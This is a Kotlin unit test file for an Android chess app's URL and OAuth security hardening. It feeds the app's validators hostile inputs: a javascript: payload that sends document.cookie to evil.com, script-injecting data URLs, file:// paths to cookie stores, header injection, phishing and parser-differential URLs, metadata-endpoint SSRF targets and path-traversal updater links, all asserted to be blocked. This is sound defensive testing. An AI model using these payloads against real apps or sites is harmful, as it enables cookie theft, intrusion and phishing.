package com.duckchess.live.security

import android.content.SharedPreferences
import com.duckchess.live.chess.ChessPosition
import com.duckchess.live.config.SettingsStore
import com.duckchess.live.engine.MoveQualityClassifier
import com.duckchess.live.model.EngineLine
import com.duckchess.live.model.EvalScore
import com.duckchess.live.model.EvalType
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class SecurityHardeningTest {

    @Test
    fun `sanitizeUserChessUrl blocks dangerous schemes and parser differentials`() {
        val maliciousInputs = listOf(
            "",
            "   ",
            "javascript:alert(document.cookie)",
            "   JAVASCRIPT:fetch('https://evil.com?'+document.cookie)",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:msgbox(1)",
            "file:///data/data/com.duckchess.live/app_webview/Default/Cookies",
            "file:/sdcard/Download/exploit.html",
            "content://com.duckchess.live.provider/cookies",
            "intent://www.chess.com#Intent;scheme=https;package=com.evil;end",
            "about:blank",
            "blob:https://www.chess.com/550e8400-e29b-41d4-a716-446655440000",
            "market://details?id=com.evil",
            "ws://evil.com/socket",
            "wss://evil.com/socket",
            // WHATWG backslash differential & control characters
            "https://evil.com\\@www.chess.com/login",
            "https://www.chess.com\\evil.com/play",
            "https://www.chess.com/play\r\nX-Injected: 1",
            "https://www.chess.com/play\u0000",
            // Credential / authority phishing (@)
            "https://www.chess.com@evil.com/login",
            "https://user:password@www.chess.com/play/online"
        )

        for (payload in maliciousInputs) {
            assertNull("Expected malicious URL to be rejected: $payload", UrlSecurityValidator.sanitizeUserChessUrl(payload))
        }
    }

    @Test
    fun `sanitizeUserChessUrl blocks localhost private IPs mDNS and engine virtual origin`() {
        val internalTargets = listOf(
            "https://duckchess.local/engine-worker.html",
            "https://anything.local/",
            "https://appassets.androidplatform.net/engine-worker.html",
            "https://engine-0123456789abcdef0123456789abcdef.appassets.androidplatform.net/engine-worker.html",
            "https://localhost/play",
            "https://sub.localhost/play",
            "https://127.0.0.1:8080/",
            "https://10.0.0.1/",
            "https://192.168.1.1/",
            "https://172.16.0.1/",
            "https://169.254.169.254/latest/meta-data/",
            "https://[::1]/",
            "https://[::ffff:127.0.0.1]/",
            "https://2130706433/",
            "https://0x7f.0.0.1/",
            "https://0177.0.0.1/"
        )

        for (target in internalTargets) {
            assertNull("Expected internal/reserved host to be blocked: $target", UrlSecurityValidator.sanitizeUserChessUrl(target))
            assertFalse("Expected WebView request guard to block: $target", UrlSecurityValidator.isAllowedWebViewRequestUrl(target))
        }
    }

    @Test
    fun `sanitizeUserChessUrl upgrades HTTP cleanly strips port 80 and strips tokens from persisted URL`() {
        val upgraded = UrlSecurityValidator.upgradeMainFrameHttpToHttps("http://www.chess.com:80/play/online?session=secret123#frag")
        assertEquals("https://www.chess.com/play/online?session=secret123#frag", upgraded)

        val sanitizedPlay = UrlSecurityValidator.sanitizeUserChessUrl("www.chess.com/play/online?auth_key=abc#token=xyz")
        assertNotNull(sanitizedPlay)
        assertEquals("https://www.chess.com/play/online?auth_key=abc#token=xyz", sanitizedPlay!!.loadableUrl)
        assertEquals("https://www.chess.com/play/online", sanitizedPlay.persistedSafeUrl)

        // Sensitive auth paths must never persist magic-link / login paths to SharedPreferences
        val sanitizedLogin = UrlSecurityValidator.sanitizeUserChessUrl("https://www.chess.com/vi/login?returnUrl=/play")
        assertNotNull(sanitizedLogin)
        assertEquals("https://www.chess.com/", sanitizedLogin!!.persistedSafeUrl)
    }

    @Test
    fun `isSensitiveAuthUrl catches localized nested encoded SPA and OAuth login routes without blocking gameplay`() {
        val sensitiveUrls = listOf(
            "https://www.chess.com/login",
            "https://www.chess.com/vi/login",
            "https://www.chess.com/es/login",
            "https://www.chess.com/login_and_go?returnUrl=https://www.chess.com/play",
            "https://www.chess.com//login",
            "https://www.chess.com/%6Cogin",
            "https://www.chess.com/vi/register",
            "https://www.chess.com/forgot",
            "https://www.chess.com/settings/password",
            "https://www.chess.com/settings/two-factor",
            "https://lichess.org/login",
            "https://lichess.org/signup",
            "https://lichess.org/account/passwd",
            "https://lichess.org/account/twofactor",
            "https://lichess.org/account/security",
            "https://custom-chess.org/#/login",
            "https://custom-chess.org/play?modal=signin",
            "https://accounts.google.com/o/oauth2/v2/auth?client_id=123",
            "https://appleid.apple.com/auth/authorize?client_id=com.chess",
            "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
            "https://www.facebook.com/v18.0/dialog/oauth",
            "https://discord.com/oauth2/authorize"
        )
        for (u in sensitiveUrls) {
            assertTrue("Expected auth URL to be flagged sensitive: $u", UrlSecurityValidator.isSensitiveAuthUrl(u))
        }

        val gameplayUrls = listOf(
            "https://www.chess.com/play/online",
            "https://www.chess.com/play/computer",
            "https://www.chess.com/game/live/121987654321",
            "https://www.chess.com/vi/play/online",
            "https://lichess.org/",
            "https://lichess.org/AbCdEfGh1234",
            "https://lichess.org/analysis"
        )
        for (u in gameplayUrls) {
            assertFalse("Expected gameplay URL NOT to pause vision capture: $u", UrlSecurityValidator.isSensitiveAuthUrl(u))
        }
    }

    @Test
    fun `classifySiteOrigin prevents phishing domain spoofing of ChessCom and Lichess pills`() {
        assertEquals(
            UrlSecurityValidator.SiteOriginKind.ChessCom,
            UrlSecurityValidator.classifySiteOrigin("https://www.chess.com/play/online")
        )
        assertEquals(
            UrlSecurityValidator.SiteOriginKind.Lichess,
            UrlSecurityValidator.classifySiteOrigin("https://lichess.org/")
        )

        val spoof1 = UrlSecurityValidator.classifySiteOrigin("https://chess.com.evil-login.net/login")
        assertTrue(spoof1 is UrlSecurityValidator.SiteOriginKind.Custom)
        assertEquals("chess.com.evil-login.net", (spoof1 as UrlSecurityValidator.SiteOriginKind.Custom).host)

        val spoof2 = UrlSecurityValidator.classifySiteOrigin("https://evil.net/auth?site=chess.com&next=lichess.org")
        assertTrue(spoof2 is UrlSecurityValidator.SiteOriginKind.Custom)
        assertEquals("evil.net", (spoof2 as UrlSecurityValidator.SiteOriginKind.Custom).host)

        val spoof3 = UrlSecurityValidator.classifySiteOrigin("https://www.chess.com@evil.net/login")
        assertEquals(UrlSecurityValidator.SiteOriginKind.Invalid, spoof3)
    }

    @Test
    fun `mainFrame whitelist blocks unapproved external links and OAuth while suffix label defeats left-prefix phishing`() {
        // Chess.com & Lichess always allowed in main frame
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation("https://www.chess.com/play/online", null))
        assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation("https://lichess.org/AbCdEf", null))

        // Phishing link clicked inside Chess.com chat must NOT be allowed when no custom host approved
        val chatPhish = "https://accounts.google.com.evil.tld/oauth/signin"
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(chatPhish, approvedCustomHost = null))
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(chatPhish, approvedCustomHost = "lichess.org"))

        // Only the exact user-approved custom chess domain (and its subdomains) may navigate in main frame
        assertTrue(
            UrlSecurityValidator.isAllowedInAppMainFrameNavigation(
                "https://play.chesstempo.com/chess-tactics/",
                approvedCustomHost = "chesstempo.com"
            )
        )
        assertFalse(
            UrlSecurityValidator.isAllowedInAppMainFrameNavigation(
                "https://chesstempo.com.evil.tld/",
                approvedCustomHost = "chesstempo.com"
            )
        )

        // RFC 8252 [HIGH-07]: Official external OAuth providers are detected accurately, forbidden from
        // rendering inside Embedded WebView, and routed to Chrome Custom Tabs (CustomTabsIntent),
        // while first-party Chess.com / Lichess login stays allowed inside the hardened WebView!
        val oauthProviders = listOf(
            "https://accounts.google.com/o/oauth2/v2/auth?client_id=123",
            "https://accounts.google.com.vn/signin/v2/identifier",
            "https://accounts.youtube.com/accounts/SetSID",
            "https://appleid.apple.com/auth/authorize",
            "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
            "https://www.facebook.com/v18.0/dialog/oauth",
            "https://discord.com/oauth2/authorize"
        )
        for (oauthUrl in oauthProviders) {
            assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(oauthUrl))
            assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(oauthUrl, approvedCustomHost = null))
            assertEquals(
                UrlSecurityValidator.MainFrameNavigationAction.OPEN_IN_CUSTOM_TAB,
                UrlSecurityValidator.decideMainFrameNavigation(oauthUrl, approvedCustomHost = null)
            )
            assertTrue(UrlSecurityValidator.isSensitiveAuthUrl(oauthUrl))
        }
        assertFalse(UrlSecurityValidator.isExternalOAuthProviderUrl("https://accounts.google.com.evil.tld/oauth"))
        assertFalse(UrlSecurityValidator.isExternalOAuthProviderUrl("https://accounts.google.evil.com/oauth"))

        val firstPartyLoginUrls = listOf(
            "https://www.chess.com/login",
            "https://www.chess.com/vi/login",
            "https://lichess.org/login",
            "https://lichess.org/account/twofactor"
        )
        for (loginUrl in firstPartyLoginUrls) {
            assertFalse(UrlSecurityValidator.isExternalOAuthProviderUrl(loginUrl))
            assertTrue(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(loginUrl, approvedCustomHost = null))
            assertEquals(
                UrlSecurityValidator.MainFrameNavigationAction.ALLOW_IN_WEBVIEW,
                UrlSecurityValidator.decideMainFrameNavigation(loginUrl, approvedCustomHost = null)
            )
            assertTrue(UrlSecurityValidator.requiresPendingOAuthCookiePurge(loginUrl))
        }

        // Toolbar domain label MUST preserve the trailing registrable domain (eTLD+1), never left-truncating to "accounts.google.…"
        val realGoogleLabel = UrlSecurityValidator.formatVisibleDomainLabel("accounts.google.com", maxLen = 22)
        val phishGoogleLabel = UrlSecurityValidator.formatVisibleDomainLabel("accounts.google.com.evil.tld", maxLen = 22)
        assertEquals("accounts.google.com", realGoogleLabel)
        assertTrue("Phishing registrable suffix .evil.tld must remain visible: $phishGoogleLabel", phishGoogleLabel.endsWith(".evil.tld"))
        assertFalse(realGoogleLabel == phishGoogleLabel)
    }

    @Test
    fun `Google 2SV SetSID long OAuth URLs and BotGuard blob subresources are allowed while XSS data HTML stays blocked`() {
        val longToken = "A".repeat(4200)
        val setSidUrl = "https://accounts.youtube.com/accounts/SetSID?ssdc=1&sidt=$longToken&continue=https%3A%2F%2Faccounts.google.com%2Fsignin%2Foauth%2Fconsent%3Fstate%3D[abc|def]"
        assertTrue(UrlSecurityValidator.isAllowedWebViewRequestUrl(setSidUrl))
        assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(setSidUrl))
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(setSidUrl, approvedCustomHost = null))
        assertEquals(
            UrlSecurityValidator.MainFrameNavigationAction.OPEN_IN_CUSTOM_TAB,
            UrlSecurityValidator.decideMainFrameNavigation(setSidUrl, approvedCustomHost = null)
        )
        assertTrue(UrlSecurityValidator.isSensitiveAuthUrl(setSidUrl))

        val gdsUrl = "https://gds.google.com/web/chip?hl=en&continue=https%3A%2F%2Faccounts.google.com%2F"
        assertTrue(UrlSecurityValidator.isExternalOAuthProviderUrl(gdsUrl))
        assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(gdsUrl, approvedCustomHost = null))
        assertEquals(
            UrlSecurityValidator.MainFrameNavigationAction.OPEN_IN_CUSTOM_TAB,
            UrlSecurityValidator.decideMainFrameNavigation(gdsUrl, approvedCustomHost = null)
        )

        // Subresources needed by Google BotGuard & chess web apps
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://accounts.google.com/550e8400-e29b-41d4-a716-446655440000"))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://www.chess.com/550e8400-e29b-41d4-a716-446655440000"))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="))
        assertTrue(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:font/woff2;base64,d09GMg=="))

        // Dangerous subresources must stay 403 blocked
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("data:text/html,<script>alert(1)</script>"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:http://accounts.google.com/123"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("blob:https://localhost/123"))
        assertFalse(UrlSecurityValidator.isAllowedWebViewSubresourceUrl("https://duckchess.local/engine-worker.html"))
    }

    @Test
    fun `validateTrustedGitHubReleaseUrl blocks shared CDN bucket spoofing and dot-segment traversal`() {
        assertEquals(
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk",
            UrlSecurityValidator.validateTrustedGitHubReleaseUrl(
                "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk",
                requireApkAsset = true
            )
        )
        assertEquals(
            "https://github.com/duckconvitt/duckchess-android/releases/tag/v2.4",
            UrlSecurityValidator.validateTrustedGitHubReleaseUrl(
                "https://github.com/duckconvitt/duckchess-android/releases/tag/v2.4",
                requireApkAsset = false
            )
        )

        val untrustedUpdaterUrls = listOf(
            "https://objects.githubusercontent.com/github-production-release-asset-2e65be/99999/malware.apk",
            "https://github.com/duckconvitt/duckchess-android/../../attacker/evil/releases/download/v9.9/duckchess-live.apk",
            "https://github.com/duckconvitt/duckchess-android/%2e%2e/%2e%2e/attacker/evil/releases/download/v9.9/duckchess-live.apk",
            "https://github.com/duckconvitt.evil.com/duckchess-android/releases/download/v2.4/duckchess-live.apk",
            "https://github.com/duckconvitt/duckchess-android/files/123456/malware.apk",
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/not-an-apk.exe",
            "https://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk?redirect=https://evil.com",
            "http://github.com/duckconvitt/duckchess-android/releases/download/v2.4/duckchess-live.apk"
        )
        for (bad in untrustedUpdaterUrls) {
            assertNull(
                "Expected updater URL validator to reject: $bad",
                UrlSecurityValidator.validateTrustedGitHubReleaseUrl(bad, requireApkAsset = true)
            )
            assertNull(
                "Expected tag URL validator to reject: $bad",
                UrlSecurityValidator.validateTrustedGitHubReleaseUrl(bad, requireApkAsset = false)
            )
        }
    }

    @Test
    fun `ChessPosition fromFen and MoveQualityClassifier resist oversized input and 32-bit integer overflow`() {
        val hugeFen = "rnbqkbnr/pppppppp/8/8/8/8/PPPPPPPP/RNBQKBNR w KQkq - 0 1 " + "x".repeat(200)
        assertNull(ChessPosition.fromFen(hugeFen))

        val extremeCountersPos = ChessPosition.fromFen(
            "rnbqkbnr/pppppppp/8/8/4P3/8/PPPP1PPP/RNBQKBNR b KQkq e4 2147483647 2147483647"
        )
        assertNotNull(extremeCountersPos)
        // Invalid en-passant square e4 (rank 4 instead of rank 3/6) must be stripped to -1
        assertEquals(-1, extremeCountersPos!!.epSquare)
        assertTrue(extremeCountersPos.halfmoveClock in 0..1000)
        assertTrue(extremeCountersPos.fullmoveNumber in 1..10_000)

        val e7e5 = extremeCountersPos.parseUciMove("e7e5")
        assertNotNull(e7e5)
        val afterMove = extremeCountersPos.applyMove(e7e5!!)
        assertTrue(afterMove.halfmoveClock >= 0)
        assertTrue(afterMove.fullmoveNumber >= 1)

        // MoveQualityClassifier must never overflow 32-bit Int on extreme CP or MATE scores
        val startPos = ChessPosition.start()
        val lines = listOf(
            EngineLine(
                rank = 1,
                move = "e2e4",
                san = "e4",
                evaluation = EvalScore(EvalType.MATE, Int.MAX_VALUE),
                depth = 20,
                pv = listOf("e2e4", "e7e5")
            ),
            EngineLine(
                rank = 2,
                move = "d2d4",
                san = "d4",
                evaluation = EvalScore(EvalType.CP, Int.MIN_VALUE),
                depth = 20,
                pv = listOf("d2d4", "d7d5")
            )
        )
        val suggestions = MoveQualityClassifier.buildMoveSuggestions(startPos, lines)
        // Before overflow clamping, bestScore - Int.MIN_VALUE overflowed negative -> loss = 0 -> falsely kept d2d4.
        // With overflow clamping, loss > 100cp properly rejects the losing d2d4 blunder and keeps only e2e4.
        assertEquals(1, suggestions.size)
        assertEquals("e2e4", suggestions[0].move)
    }

    @Test
    fun `HIGH-07 resolveCompliantWebViewUserAgent never strips wv marker per RFC 8252`() {
        val rawWebViewUa =
            "Mozilla/5.0 (Linux; Android 14; Pixel 8 Build/UQ1A.240205.004; wv) " +
                "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/124.0.6367.82 Mobile Safari/537.36"
        val resolved = UrlSecurityValidator.resolveCompliantWebViewUserAgent(rawWebViewUa)
        assertEquals(rawWebViewUa, resolved)
        assertTrue("WebView '; wv' marker must remain intact for RFC 8252 compliance", resolved!!.contains("; wv"))
        assertNull(UrlSecurityValidator.resolveCompliantWebViewUserAgent(null))
        assertNull(UrlSecurityValidator.resolveCompliantWebViewUserAgent("   "))
    }

    @Test
    fun `HIGH-07 regional Google OAuth domains are recognized extracted and offloaded to Custom Tabs`() {
        val regionalOAuthUrls = listOf(
            "https://accounts.google.com.vn/v3/signin/identifier?hl=vi",
            "https://accounts.google.vn/o/oauth2/v2/auth?client_id=abc",
            "https://accounts.google.co.jp/signin/v2/challenge/totp",
            "https://accounts.google.co.uk/o/oauth2/auth",
            "https://accounts.google.com.sg/accounts/SetSID",
            "https://accounts.google.de/v3/signin/confirmidentifier",
            "https://accounts.google.pl/o/oauth2/v2/auth"
        )
        for (url in regionalOAuthUrls) {
            assertTrue("Expected regional Google OAuth URL to be recognized: $url", UrlSecurityValidator.isExternalOAuthProviderUrl(url))
            // Even if user somehow approved that host as custom host, Embedded WebView must never load external OAuth
            assertFalse(UrlSecurityValidator.isAllowedInAppMainFrameNavigation(url, approvedCustomHost = "accounts.google.com.vn"))
            assertEquals(
                UrlSecurityValidator.MainFrameNavigationAction.OPEN_IN_CUSTOM_TAB,
                UrlSecurityValidator.decideMainFrameNavigation(url, approvedCustomHost = "accounts.google.com.vn")
            )
            assertTrue(UrlSecurityValidator.requiresPendingOAuthCookiePurge(url))
        }

        // Dynamic extraction from primary URL and URL-encoded continue/redirect params
        val nestedContinueUrl =
            "https://www.chess.com/callback/auth?continue=https%3A%2F%2Faccounts.google.com.vn%2Fv3%2Fsignin&fallback=https://accounts.google.ch/o/oauth2"
        val extracted = UrlSecurityValidator.extractExternalOAuthHosts(nestedContinueUrl)
        assertTrue(extracted.contains("accounts.google.com.vn"))
        assertTrue(extracted.contains("accounts.google.ch"))
        assertFalse("First-party chess.com must never be extracted as an external OAuth purge host", extracted.contains("www.chess.com"))

        // Spoofed / non-Google TLDs must be rejected
        assertFalse(UrlSecurityValidator.isOfficialRegionalGoogleAccountsHost("accounts.google.com.evil.tld"))
        assertFalse(UrlSecurityValidator.isOfficialRegionalGoogleAccountsHost("accounts.google.evil.com"))
        assertFalse(UrlSecurityValidator.isOfficialRegionalGoogleAccountsHost("accounts.google.xyz"))
        assertTrue(UrlSecurityValidator.extractExternalOAuthHosts("https://accounts.google.com.evil.tld/oauth").isEmpty())
    }

    @Test
    fun `HIGH-07 WebSessionCleaner expires regional and dynamic OAuth cookies across all subpaths and flushes`() {
        val expectedSubpaths = listOf("/", "/signin", "/o", "/o/oauth2", "/accounts", "/auth", "/v3/signin")
        assertEquals(expectedSubpaths, WebSessionCleaner.OAUTH_COOKIE_SUBPATHS)

        val targets = WebSessionCleaner.resolveOAuthPurgeTargets(
            listOf("https://accounts.google.ch/v3/signin/identifier")
        )
        val targetMap = targets.associateBy { it.host }
        assertTrue(targetMap.containsKey("accounts.google.com"))
        assertTrue(targetMap["accounts.google.com"]!!.domains.contains(".google.com"))
        assertTrue(targetMap.containsKey("accounts.google.com.vn"))
        assertTrue(targetMap["accounts.google.com.vn"]!!.domains.contains(".google.com.vn"))
        assertTrue(targetMap.containsKey("accounts.youtube.com"))
        assertTrue(targetMap.containsKey("myaccount.google.com"))
        assertTrue(targetMap.containsKey("appleid.apple.com"))
        assertTrue(targetMap["appleid.apple.com"]!!.domains.contains(".apple.com"))
        assertTrue(targetMap.containsKey("accounts.google.ch"))
        assertTrue(targetMap["accounts.google.ch"]!!.domains.contains(".google.ch"))

        // Simulate sub-path-scoped master SSO cookies that root getCookie("https://host/") would miss!
        val subPathCookies = mapOf(
            "https://accounts.google.com.vn/signin" to "GAPS=1:vn_secret; __Host-GAPS=1:host_secret",
            "https://accounts.google.ch/v3/signin" to "LSID=ch_master_sso",
            "https://appleid.apple.com/auth" to "myacinfo=apple_master_sso",
            "https://www.chess.com/" to "PHPSESSID=keep_first_party_chess_session"
        )
        val recordedSetCookies = mutableListOf<Pair<String, String>>()
        var flushCount = 0

        val fakeOps = object : WebSessionCleaner.CookieOperations {
            override fun getCookie(url: String): String? = subPathCookies[url]
            override fun setCookie(url: String, value: String) {
                recordedSetCookies.add(url to value)
            }
            override fun flush() {
                flushCount++
            }
        }

        WebSessionCleaner.purgeExternalOAuthProviderCookiesOnly(
            extraUrlsOrHosts = listOf("https://accounts.google.ch/v3/signin/identifier"),
            cookieOps = fakeOps
        )

        assertEquals("CookieManager.flush() must be invoked immediately after expiring SSO cookies", 1, flushCount)

        // Verify every sub-path received both host-only and regional Domain=.google.com.vn expiration headers
        for (subPath in expectedSubpaths) {
            assertTrue(
                "Missing host-only expiration on accounts.google.com.vn$subPath",
                recordedSetCookies.any { (url, hdr) ->
                    url == "https://accounts.google.com.vn$subPath" &&
                        hdr == "GAPS=; Path=$subPath; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure"
                }
            )
            assertTrue(
                "Missing .google.com.vn domain expiration on accounts.google.com.vn$subPath",
                recordedSetCookies.any { (url, hdr) ->
                    url == "https://accounts.google.com.vn$subPath" &&
                        hdr == "GAPS=; Domain=.google.com.vn; Path=$subPath; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure"
                }
            )
            assertTrue(
                "Missing dynamic .google.ch domain expiration on accounts.google.ch$subPath",
                recordedSetCookies.any { (url, hdr) ->
                    url == "https://accounts.google.ch$subPath" &&
                        hdr == "LSID=; Domain=.google.ch; Path=$subPath; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure"
                }
            )
            assertTrue(
                "Missing .apple.com domain expiration on appleid.apple.com$subPath",
                recordedSetCookies.any { (url, hdr) ->
                    url == "https://appleid.apple.com$subPath" &&
                        hdr == "myacinfo=; Domain=.apple.com; Path=$subPath; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure"
                }
            )
        }

        // First-party Chess.com / Lichess cookies must NEVER be touched by purgeExternalOAuthProviderCookiesOnly
        assertFalse(
            "First-party chess.com cookies must remain untouched",
            recordedSetCookies.any { (url, hdr) -> url.contains("chess.com") || hdr.contains("chess.com") }
        )
    }

    @Test
    fun `HIGH-07 SettingsStore persists pendingOAuthCookiePurge across simulated 2FA process death`() {
        val backingPrefs = InMemorySharedPreferences()
        val storeBeforeKill = SettingsStore(backingPrefs)
        assertFalse(storeBeforeKill.isPendingOAuthCookiePurge())
        assertTrue(storeBeforeKill.getPendingOAuthHosts().isEmpty())

        // Verify /login, /oauth, /auth, /callback all trigger requiresPendingOAuthCookiePurge
        val triggerRoutes = listOf(
            "https://www.chess.com/login",
            "https://www.chess.com/oauth/google",
            "https://www.chess.com/auth/apple",
            "https://www.chess.com/callback/google",
            "https://lichess.org/callback"
        )
        for (route in triggerRoutes) {
            assertTrue("Expected auth route to require pending purge flag: $route", UrlSecurityValidator.requiresPendingOAuthCookiePurge(route))
        }
        assertFalse(UrlSecurityValidator.requiresPendingOAuthCookiePurge("https://www.chess.com/play/online"))

        // User enters login & regional Google OAuth, then switches to 2FA Authenticator app and OS kills process
        storeBeforeKill.markPendingOAuthCookiePurge("https://www.chess.com/login")
        storeBeforeKill.markPendingOAuthCookiePurge("https://accounts.google.com.vn/v3/signin/identifier")
        storeBeforeKill.markPendingOAuthCookiePurge("https://accounts.google.co.th/o/oauth2/v2/auth")
        assertTrue(storeBeforeKill.isPendingOAuthCookiePurge())

        // Cold restart: new SettingsStore instance reads persisted SharedPreferences state
        val storeAfterRestart = SettingsStore(backingPrefs)
        assertTrue("pendingOAuthCookiePurge must survive process restart", storeAfterRestart.isPendingOAuthCookiePurge())
        assertEquals(
            setOf("accounts.google.com.vn", "accounts.google.co.th"),
            storeAfterRestart.getPendingOAuthHosts()
        )

        // After onCreate/onResume executes purgeExternalOAuthProviderCookiesOnly, flag & host list clear cleanly
        storeAfterRestart.clearPendingOAuthCookiePurge()
        assertFalse(storeAfterRestart.isPendingOAuthCookiePurge())
        assertTrue(storeAfterRestart.getPendingOAuthHosts().isEmpty())

        val storeVerifyCleared = SettingsStore(backingPrefs)
        assertFalse(storeVerifyCleared.isPendingOAuthCookiePurge())
        assertTrue(storeVerifyCleared.getPendingOAuthHosts().isEmpty())
    }

    private class InMemorySharedPreferences : SharedPreferences {
        private val data = LinkedHashMap<String, Any?>()

        override fun getAll(): MutableMap<String, *> = LinkedHashMap(data)
        override fun getString(key: String?, defValue: String?): String? = (data[key] as? String) ?: defValue

        @Suppress("UNCHECKED_CAST")
        override fun getStringSet(key: String?, defValues: MutableSet<String>?): MutableSet<String>? =
            (data[key] as? Set<String>)?.toMutableSet() ?: defValues

        override fun getInt(key: String?, defValue: Int): Int = (data[key] as? Int) ?: defValue
        override fun getLong(key: String?, defValue: Long): Long = (data[key] as? Long) ?: defValue
        override fun getFloat(key: String?, defValue: Float): Float = (data[key] as? Float) ?: defValue
        override fun getBoolean(key: String?, defValue: Boolean): Boolean = (data[key] as? Boolean) ?: defValue
        override fun contains(key: String?): Boolean = data.containsKey(key)
        override fun edit(): SharedPreferences.Editor = EditorImpl()
        override fun registerOnSharedPreferenceChangeListener(listener: SharedPreferences.OnSharedPreferenceChangeListener?) {}
        override fun unregisterOnSharedPreferenceChangeListener(listener: SharedPreferences.OnSharedPreferenceChangeListener?) {}

        private inner class EditorImpl : SharedPreferences.Editor {
            private val staged = LinkedHashMap<String, Any?>()
            private val removals = HashSet<String>()
            private var clearAll = false

            override fun putString(key: String, value: String?): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putStringSet(key: String, values: MutableSet<String>?): SharedPreferences.Editor =
                apply { staged[key] = values?.toSet() }
            override fun putInt(key: String, value: Int): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putLong(key: String, value: Long): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putFloat(key: String, value: Float): SharedPreferences.Editor = apply { staged[key] = value }
            override fun putBoolean(key: String, value: Boolean): SharedPreferences.Editor = apply { staged[key] = value }
            override fun remove(key: String): SharedPreferences.Editor = apply { removals.add(key) }
            override fun clear(): SharedPreferences.Editor = apply { clearAll = true }
            override fun commit(): Boolean {
                apply()
                return true
            }
            override fun apply() {
                if (clearAll) data.clear()
                for (k in removals) data.remove(k)
                for ((k, v) in staged) {
                    if (v == null) data.remove(k) else data[k] = v
                }
            }
        }
    }
}
